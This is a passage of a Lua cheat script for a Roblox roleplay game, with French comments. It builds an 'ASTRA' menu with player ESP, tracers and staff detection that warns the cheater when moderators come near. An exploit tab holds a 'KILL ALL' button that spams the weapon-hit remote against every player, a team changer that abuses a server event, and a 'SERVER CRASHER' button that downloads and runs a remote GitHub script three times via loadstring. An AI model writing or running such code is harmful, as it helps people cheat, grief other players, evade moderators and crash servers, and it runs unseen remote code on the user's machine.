                    nextChar = plr.Character
                else
                    pcall(function()
                        nextChar = plr.CharacterAdded:Wait()
                    end)
                end

                if trackOn and nextChar and plr.Parent and ensureESP then
                    task.wait(0.35)
                    ensureESP(plr, nextChar)
                end
            end)
        end
    end))

    table.insert(obj.conns, char.AncestryChanged:Connect(function(_, parent)
        if not parent then
            cleanESP(plr)
        end
    end))

    table.insert(obj.conns, hum.HealthChanged:Connect(function()
        updateHealthBar()
    end))

    local frameCount = 0

    table.insert(obj.conns, RunService.RenderStepped:Connect(function()
        if not char or not char.Parent or not hrp or not hrp.Parent or not head or not head.Parent then
            cleanESP(plr)
            return
        end

        local myRoot = getRoot()
        local dist = 0

        if myRoot then
            dist = math.floor((hrp.Position - myRoot.Position).Magnitude)
        end

        local tooFar = dist > espMaxDistance

        if bb and bb.Parent then bb.Enabled = not tooFar end
        if footBb and footBb.Parent then footBb.Enabled = false end
        if hl and hl.Parent then hl.Enabled = not tooFar end

        lName.Visible = espOptions.name and not tooFar
        lTeam.Visible = not tooFar
        lDist.Visible = espOptions.distance and not tooFar
        hpBg.Visible = espOptions.health and not tooFar

        if not tooFar then
            lName.Text = plr.Name
            lDist.Text = dist .. "m"
            updateTeamLabel()

            local weaponsText = collectWeapons()
            weaponLabel.Text = weaponsText
            footBb.Enabled = weaponsText ~= ""

            refreshESPLayout(dist)
            updateHealthBar()
        end

        frameCount += 1

        if STAFFDetectOn then
            local staffNow = staffLocked[plr.Name] == true

            if frameCount % 10 == 0 then
                staffNow = isSuspectedSTAFF(plr)
            end

            setStaffVisual(staffNow)

            if staffNow and not tooFar then
                tryStaffProximityNotification(plr, dist)
            end
        else
            staffLocked[plr.Name] = nil
            staffNotifyInside[tostring(plr.UserId or plr.Name)] = nil
            setStaffVisual(false)
        end
    end))

    updateTeamLabel()
    weaponLabel.Text = collectWeapons()
    footBb.Enabled = weaponLabel.Text ~= ""
    refreshESPLayout(0)
    updateHealthBar()

    if STAFFDetectOn and isSuspectedSTAFF(plr) then
        setStaffVisual(true)
    end

    espObjects[plr.Name] = obj
end

local espCharConns = {}
local espCharRemovingConns = {}

ensureESP = function(plr, char)
    if not trackOn or not plr or plr == LocalPlayer or not plr.Parent then return end
    char = char or plr.Character
    if not char or not char.Parent then return end

    if espPending[plr.Name] then return end
    espPending[plr.Name] = true

    task.spawn(function()
        pcall(function()
            local hrp = char:FindFirstChild("HumanoidRootPart") or char:WaitForChild("HumanoidRootPart", 8)
            local hum = char:FindFirstChildOfClass("Humanoid")
            local timeout = tick() + 8

            while not hum and tick() < timeout do
                task.wait(0.1)
                hum = char:FindFirstChildOfClass("Humanoid")
            end

            if not trackOn or not plr.Parent or plr.Character ~= char then return end
            if not hrp or not hum then return end
            if hum.Health <= 0 and not isInfHumanoid(hum) then return end

            setupESP(plr, char)
        end)
        espPending[plr.Name] = nil
    end)
end

local function subscribeESP(plr)
    if plr == LocalPlayer then return end

    if espCharConns[plr.Name] then espCharConns[plr.Name]:Disconnect() end
    if espCharRemovingConns[plr.Name] then espCharRemovingConns[plr.Name]:Disconnect() end

    espCharConns[plr.Name] = plr.CharacterAdded:Connect(function(char)
        if trackOn then ensureESP(plr, char) end
    end)

    espCharRemovingConns[plr.Name] = plr.CharacterRemoving:Connect(function()
        cleanESP(plr)
    end)

    if trackOn and plr.Character then
        ensureESP(plr, plr.Character)
    end
end

for _, p in pairs(Players:GetPlayers()) do subscribeESP(p) end
Players.PlayerAdded:Connect(function(p)
    subscribeESP(p)
    if trackOn then
        local char = p.Character
        if not char then
            local conn; conn = p.CharacterAdded:Connect(function(c)
                conn:Disconnect()
                if trackOn then ensureESP(p, c) end
            end)
        else
            ensureESP(p, char)
        end
    end
end)

Players.PlayerRemoving:Connect(function(p)
    cleanESP(p)
    if espCharConns[p.Name] then espCharConns[p.Name]:Disconnect(); espCharConns[p.Name]=nil end
    if espCharRemovingConns[p.Name] then espCharRemovingConns[p.Name]:Disconnect(); espCharRemovingConns[p.Name]=nil end
    espPending[p.Name]=nil
    playerSnapshots[p.Name]=nil
    staffLocked[p.Name]=nil
end)

task.spawn(function()
    while true do
        task.wait(1.5)
        if trackOn then
            for _, plr in pairs(Players:GetPlayers()) do
                if plr ~= LocalPlayer then
                    local char = plr.Character
                    if char then
                        local hum = char:FindFirstChildOfClass("Humanoid")
                        if not isESPValid(plr) and (not hum or hum.Health > 0 or isInfHumanoid(hum)) then
                            ensureESP(plr, char)
                        end
                    else
                        if espObjects[plr.Name] then cleanESP(plr) end
                    end
                end
            end
        end
    end
end)


--====================================================
--====================================================
-- TRACERS • TEAM COLOR / STAFF RGB
--====================================================
RunService.RenderStepped:Connect(function()
    local camera = workspace.CurrentCamera
    if not camera then return end

    local viewport = camera.ViewportSize
    local origin = Vector2.new(viewport.X / 2, viewport.Y - 2)

    for _, plr in ipairs(Players:GetPlayers()) do
        if plr == LP or plr == LocalPlayer or plr == Players.LocalPlayer then
            local selfLine = tracerObjects[plr.Name]
            if selfLine then
                selfLine.Visible = false
                pcall(function() selfLine:Remove() end)
                tracerObjects[plr.Name] = nil
            end
        else
            local line = tracerObjects[plr.Name]

            if not tracersOn or not trackOn then
                if line then line.Visible = false end
            else
                local char = plr.Character
                local hum = char and char:FindFirstChildOfClass("Humanoid")
                local root = char and char:FindFirstChild("HumanoidRootPart")

                if hum and root and (hum.Health > 0 or isInfHumanoid(hum)) then
                    line = line or ensureTracer(plr)
                    local point, onScreen = camera:WorldToViewportPoint(root.Position)

                    if onScreen and point.Z > 0 then
                        line.From = origin
                        line.To = Vector2.new(point.X, point.Y)
                        line.Color = getTracerColor(plr)
                        line.Visible = true
                    else
                        line.Visible = false
                    end
                elseif line then
                    line.Visible = false
                end
            end
        end
    end
end)

-- TRACKALL UI • RAYFIELD
--====================================================

ESPTab:CreateSection("TrackAll")

ESPTab:CreateToggle({
    Name = "Player ESP",
    CurrentValue = false,
    Flag = "AstraTrackAll",
    Callback = function(Value)
        trackOn = Value

        if Value then
            for _, player in ipairs(Players:GetPlayers()) do
                if player ~= LocalPlayer and player.Character then
                    ensureESP(player, player.Character)
                end
            end
            Notify("TrackAll", "Enabled")
        else
            for _, player in ipairs(Players:GetPlayers()) do
                if player ~= LocalPlayer then
                    cleanESP(player)
                end
            end
            Notify("TrackAll", "Disabled")
        end
    end
})

ESPTab:CreateToggle({
    Name = "Health ESP",
    CurrentValue = true,
    Flag = "AstraTrackHealth",
    Callback = function(Value)
        espOptions.health = Value
    end
})

ESPTab:CreateToggle({
    Name = "Name ESP",
    CurrentValue = true,
    Flag = "AstraTrackName",
    Callback = function(Value)
        espOptions.name = Value
    end
})

ESPTab:CreateToggle({
    Name = "Distance ESP",
    CurrentValue = true,
    Flag = "AstraTrackDistance",
    Callback = function(Value)
        espOptions.distance = Value
    end
})

ESPTab:CreateToggle({
    Name = "Tracers",
    CurrentValue = false,
    Flag = "AstraTrackTracers",
    Callback = function(Value)
        tracersOn = Value

        if Value then
            if not trackOn then
                trackOn = true
                for _, player in ipairs(Players:GetPlayers()) do
                    if player ~= LP and player.Character then
                        ensureESP(player, player.Character)
                    end
                end
            end
            Notify("Tracers", "ON")
        else
            for _, line in pairs(tracerObjects) do
                if line then line.Visible = false end
            end
            Notify("Tracers", "OFF")
        end
    end
})

ESPTab:CreateSlider({
    Name = "Max Distance",
    Range = {100, 5000},
    Increment = 100,
    Suffix = "m",
    CurrentValue = 1200,
    Flag = "AstraTrackMaxDistance",
    Callback = function(Value)
        espMaxDistance = Value
    end
})

ESPTab:CreateButton({
    Name = "Refresh ESP",
    Callback = function()
        if not trackOn then
            Notify("TrackAll", "Active Player ESP d'abord.")
            return
        end

        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer then
                cleanESP(player)
            end
        end

        task.wait(0.3)

        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer and player.Character then
                ensureESP(player, player.Character)
            end
        end

        Notify("TrackAll", "Rafraîchi")
    end
})

ESPTab:CreateSection("Security")

ESPTab:CreateToggle({
    Name = "STAFF Detect",
    CurrentValue = false,
    Flag = "AstraTrackStaff",
    Callback = function(Value)
        STAFFDetectOn = Value

        if Value then
            if not trackOn then
                trackOn = true
                for _, player in ipairs(Players:GetPlayers()) do
                    if player ~= LocalPlayer and player.Character then
                        ensureESP(player, player.Character)
                    end
                end
            end
            playerSnapshots = {}
            Notify("STAFF Detect", "Enabled")
        else
            for _, player in ipairs(Players:GetPlayers()) do
                local obj = espObjects[player.Name]
                if obj and obj.highlight and obj.highlight.Parent then
                    obj.highlight.FillColor = Color3.fromRGB(255,255,255)
                    obj.highlight.OutlineColor = Color3.fromRGB(255,255,255)
                end
            end
            playerSnapshots = {}
            Notify("STAFF Detect", "Disabled")
        end
    end
})

ESPTab:CreateToggle({
    Name = "STAFF Notifications",
    CurrentValue = false,
    Flag = "AstraTrackStaffNotifications",
    Callback = function(Value)
        staffNotificationsOn = Value
        staffNotifyLast = {}
        staffNotifyInside = {}

        if Value then
            if not STAFFDetectOn then
                STAFFDetectOn = true
            end
            if not trackOn then
                trackOn = true
                for _, player in ipairs(Players:GetPlayers()) do
                    if player ~= LocalPlayer and player.Character then
                        ensureESP(player, player.Character)
                    end
                end
            end
            Notify("STAFF Notifications", "Enabled")
        else
            Notify("STAFF Notifications", "Disabled")
        end
    end
})

--====================================================
-- EXPLOIT
--====================================================

ExploitTab:CreateSection(
    "Actions"
)


--====================================================
-- FAITDODOLEBB
-- Même principe que DODOBB, mais sur tous les joueurs
-- actuellement présents dans la session, sans limite de distance.
--====================================================

ExploitTab:CreateButton({
    Name = "KILL ALL",

    Callback = function()
        local character = LocalPlayer.Character
        local myRoot = character and character:FindFirstChild("HumanoidRootPart")
        local backpack = LocalPlayer:FindFirstChildOfClass("Backpack")
        local weapon = (character and character:FindFirstChild("AK-47"))
            or (backpack and backpack:FindFirstChild("AK-47"))

        if not character or not myRoot then
            Notify("KILL ALL", "Personnage indisponible.")
            return
        end

        if not weapon then
            Notify("KILL ALL", "AK-47 introuvable.")
            return
        end

        local Event = ReplicatedStorage.WeaponsSystem.Network.WeaponHit
        local NombreDeFois = 10
        local touchedPlayers = 0

        local ok, err = pcall(function()
            for _, targetPlayer in ipairs(Players:GetPlayers()) do
                if targetPlayer ~= LocalPlayer then
                    local targetCharacter = targetPlayer.Character
                    local targetHumanoid = targetCharacter
                        and targetCharacter:FindFirstChildOfClass("Humanoid")

                    local targetPart = targetCharacter and (
                        targetCharacter:FindFirstChild("UpperTorso")
                        or targetCharacter:FindFirstChild("Torso")
                        or targetCharacter:FindFirstChild("HumanoidRootPart")
                    )

                    if targetHumanoid
                        and targetHumanoid.Health > 0
                        and targetPart
                        and targetPart:IsA("BasePart") then

                        local offset = targetPart.Position - myRoot.Position
                        local distance = offset.Magnitude

                        local normal = distance > 0
                            and (-offset.Unit)
                            or Vector3.new(0, 1, 0)

                        touchedPlayers += 1
                        WatchTargetDeath(targetPlayer, targetHumanoid)

                        for i = 1, NombreDeFois do
                            Event:FireServer(
                                weapon,
                                {
                                    p = targetPart.Position,
                                    pid = 1,
                                    part = targetPart,
                                    d = distance,
                                    maxDist = math.max(distance, 1),
                                    h = targetHumanoid,
                                    m = targetPart.Material,
                                    sid = 1,
                                    t = 0.8868349010957,
                                    n = normal
                                }
                            )
                        end
                    end
                end
            end
        end)

        if ok then
            Notify(
                "KILL ALL PLAYERS",
                "Started • " .. tostring(touchedPlayers) .. " joueur(s)"
            )
        else
            Notify(
                "KILL ALL PLAYERS",
                "Erreur : " .. tostring(err)
            )
        end
    end
})


--====================================================
-- SERVER CRASHER UI
--====================================================

ExploitTab:CreateButton({
    Name = "SERVER CRASHER",

    Callback = function()

        local Players = game:GetService("Players")
        local TweenService = game:GetService("TweenService")

        local LocalPlayer = Players.LocalPlayer
        local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

        -- Supprime une ancienne interface si elle existe
        local oldGui = PlayerGui:FindFirstChild("TelAvivLoading")

        if oldGui then
            oldGui:Destroy()
        end

        --================================================
        -- GUI PRINCIPALE
        --================================================

        local ScreenGui = Instance.new("ScreenGui")
        ScreenGui.Name = "TelAvivLoading"
        ScreenGui.ResetOnSpawn = false
        ScreenGui.IgnoreGuiInset = true
        ScreenGui.DisplayOrder = 999999
        ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        ScreenGui.Parent = PlayerGui

        --================================================
        -- FOND NOIR
        --================================================

        local Background = Instance.new("Frame")
        Background.Name = "Background"
        Background.Size = UDim2.fromScale(1, 1)
        Background.Position = UDim2.fromScale(0, 0)
        Background.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
        Background.BorderSizePixel = 0
        Background.Parent = ScreenGui

        --================================================
        -- TITRE
        --================================================

        local Title = Instance.new("TextLabel")
        Title.Name = "Title"

        Title.AnchorPoint = Vector2.new(0.5, 0.5)

        Title.Position = UDim2.new(
            0.5,
            0,
            0.36,
            0
        )

        Title.Size = UDim2.new(
            0.9,
            0,
            0,
            80
        )

        Title.BackgroundTransparency = 1

        Title.Text = "TEL AVIV CRASHER"

        Title.TextColor3 = Color3.fromRGB(
            255,
            0,
            0
        )

        Title.TextStrokeColor3 = Color3.fromRGB(
            75,
            0,
            0
        )

        Title.TextStrokeTransparency = 0.15

        Title.Font = Enum.Font.GothamBlack
        Title.TextSize = 48
        Title.TextWrapped = true

        Title.TextXAlignment = Enum.TextXAlignment.Center
        Title.TextYAlignment = Enum.TextYAlignment.Center

        Title.Parent = Background

        --================================================
        -- TEXTE CHARGEMENT
        --================================================

        local LoadingText = Instance.new("TextLabel")
        LoadingText.Name = "LoadingText"

        LoadingText.AnchorPoint = Vector2.new(0.5, 0.5)

        LoadingText.Position = UDim2.new(
            0.5,
            0,
            0.48,
            0
        )

        LoadingText.Size = UDim2.new(
            0.8,
            0,
            0,
            45
        )

        LoadingText.BackgroundTransparency = 1

        LoadingText.Text = "Chargement..."

        LoadingText.TextColor3 = Color3.fromRGB(
            255,
            0,
            0
        )

        LoadingText.TextStrokeColor3 = Color3.fromRGB(
            60,
            0,
            0
        )

        LoadingText.TextStrokeTransparency = 0.4

        LoadingText.Font = Enum.Font.GothamBold
        LoadingText.TextSize = 25

        LoadingText.Parent = Background

        --================================================
        -- FOND DE LA BARRE
        --================================================

        local BarBackground = Instance.new("Frame")
        BarBackground.Name = "BarBackground"

        BarBackground.AnchorPoint = Vector2.new(0.5, 0.5)

        BarBackground.Position = UDim2.new(
            0.5,
            0,
            0.55,
            0
        )

        BarBackground.Size = UDim2.new(
            0,
            420,
            0,
            9
        )

        BarBackground.BackgroundColor3 = Color3.fromRGB(
            45,
            0,
            0
        )

        BarBackground.BorderSizePixel = 0
        BarBackground.ClipsDescendants = true

        BarBackground.Parent = Background

        local BarBackgroundCorner = Instance.new("UICorner")
        BarBackgroundCorner.CornerRadius = UDim.new(1, 0)
        BarBackgroundCorner.Parent = BarBackground

        --================================================
        -- BARRE ROUGE
        --================================================

        local Bar = Instance.new("Frame")
        Bar.Name = "Progress"

        Bar.Position = UDim2.new(
            0,
            0,
            0,
            0
        )

        Bar.Size = UDim2.new(
            0,
            0,
            1,
            0
        )

        Bar.BackgroundColor3 = Color3.fromRGB(
            255,
            0,
            0
        )

        Bar.BorderSizePixel = 0
        Bar.Parent = BarBackground

        local BarCorner = Instance.new("UICorner")
        BarCorner.CornerRadius = UDim.new(1, 0)
        BarCorner.Parent = Bar

        --================================================
        -- PETIT TEXTE
        --================================================

        local HelpText = Instance.new("TextLabel")
        HelpText.Name = "HelpText"

        HelpText.AnchorPoint = Vector2.new(0.5, 0.5)

        HelpText.Position = UDim2.new(
            0.5,
            0,
            0.60,
            0
        )

        HelpText.Size = UDim2.new(
            0.9,
            0,
            0,
            30
        )

        HelpText.BackgroundTransparency = 1

        HelpText.Text =
            "(Aucun résultat après 60 secondes ? Relancez le crasher en cliquant une seconde fois)"

        HelpText.TextColor3 = Color3.fromRGB(
            190,
            0,
            0
        )

        HelpText.Font = Enum.Font.Gotham
        HelpText.TextSize = 14
        HelpText.TextWrapped = true

        HelpText.Parent = Background

        --================================================
        -- ANIMATION CHARGEMENT
        --================================================

        task.spawn(function()

            local dots = 0

            while ScreenGui.Parent do

                dots += 1

                if dots > 3 then
                    dots = 1
                end

                LoadingText.Text =
                    "Chargement"
                    .. string.rep(".", dots)

                task.wait(0.4)

            end

        end)

        --================================================
        -- ANIMATION DE LA BARRE
        --================================================

        task.spawn(function()

            while ScreenGui.Parent do

                Bar.Size = UDim2.new(
                    0,
                    0,
                    1,
                    0
                )

                local tween = TweenService:Create(
                    Bar,

                    TweenInfo.new(
                        2,
                        Enum.EasingStyle.Linear,
                        Enum.EasingDirection.Out
                    ),

                    {
                        Size = UDim2.new(
                            1,
                            0,
                            1,
                            0
                        )
                    }
                )

                tween:Play()
                tween.Completed:Wait()

                task.wait(0.15)

            end

        end)

         local URL = "https://raw.githubusercontent.com/sixsansun/astracrash/refs/heads/main/astracrash.lua"
        local NombreDeFois = 3

        for i = 1, NombreDeFois do
            loadstring(game:HttpGet(URL))()
        end

        Notify(
            "SERVER CRASHER",
            "Loading screen started."
        )

    end
})

--====================================================
-- TEAM CHANGER
--====================================================

ExploitTab:CreateSection(
    "Team Changer"
)

local ChangeTeamEvent =
    ReplicatedStorage:
        FindFirstChild(
            "ChangeTeamEvent"
        )

local function GetTeamNames()

    local names = {}

    for _, team
        in ipairs(
            Teams:GetTeams()
        ) do

        table.insert(
            names,
            team.Name
        )

    end

    table.sort(names)

    if #names == 0 then
        table.insert(
            names,
            "No Teams Found"
        )
    end

    return names
end

local SelectedTeam = nil

local TeamDropdown

TeamDropdown =
    ExploitTab:CreateDropdown({

        Name = "Select Team",

        Options =
            GetTeamNames(),

        CurrentOption = {},

        MultipleOptions = false,

        Flag = "AstraTeam",

        Callback = function(Option)

            if typeof(Option)
                == "table" then

                SelectedTeam =
                    Option[1]

            else

                SelectedTeam =
                    Option

            end

        end
    })

ExploitTab:CreateButton({

    Name = "CHANGE TEAM",

    Callback = function()

        if not SelectedTeam
            or SelectedTeam ==
                "No Teams Found" then

            Notify(
                "Change Team",
                "Select a team."
            )

            return
        end

        ChangeTeamEvent =
            ReplicatedStorage:
                FindFirstChild(
                    "ChangeTeamEvent"
                )

        if not ChangeTeamEvent then

            Notify(
                "Change Team",
                "ERROR."
            )

            return
        end

        ChangeTeamEvent:FireServer(
            SelectedTeam
        )

        Notify(
            "Change Team",
            "• "
            .. tostring(SelectedTeam)
        )

    end
})

--====================================================
-- RESPAWN
--====================================================

LocalPlayer.CharacterAdded:Connect(
    function()

        DisableFly()
        StopTouchFling()
        SetVehicleFlyState(false, true)

        table.clear(OldCollision)

        local character = LocalPlayer.Character
        if character then
            character:WaitForChild("Humanoid")
        end

        -- Laisse le jeu appliquer ses valeurs normales de spawn
        task.wait(0.25)
        CaptureBaseMovementValues()

        local humanoid = getHumanoid()
        if humanoid then
            humanoid.WalkSpeed = BaseWalkSpeed
            humanoid.UseJumpPower = BaseUseJumpPower
            humanoid.JumpPower = BaseJumpPower
            humanoid.JumpHeight = BaseJumpHeight
        end

        if WalkSpeedSlider and WalkSpeedSlider.Set then
            pcall(function()
                WalkSpeedSlider:Set(BaseWalkSpeed)
            end)
        end

        if JumpPowerSlider and JumpPowerSlider.Set then
            pcall(function()
                JumpPowerSlider:Set(BaseJumpPower)
            end)
        end

        task.wait(0.75)

        if CONFIG.ESPEnabled or CONFIG.Detector then
            for _, player in ipairs(Players:GetPlayers()) do
                if player ~= LocalPlayer then
                    RemoveESP(player)
                    CreateESP(player)
                    UpdateESP(player)
                end
            end
        end
    end
)

--====================================================
-- CONFIG STARTUP
--====================================================

-- Intentionally not loading saved movement values here.
-- ASTRA starts from the game's current WalkSpeed / JumpPower each launch.

--====================================================
-- READY
--====================================================

Notify(
    "ASTRA ROLEPLAY",
    "All systems ready."
)
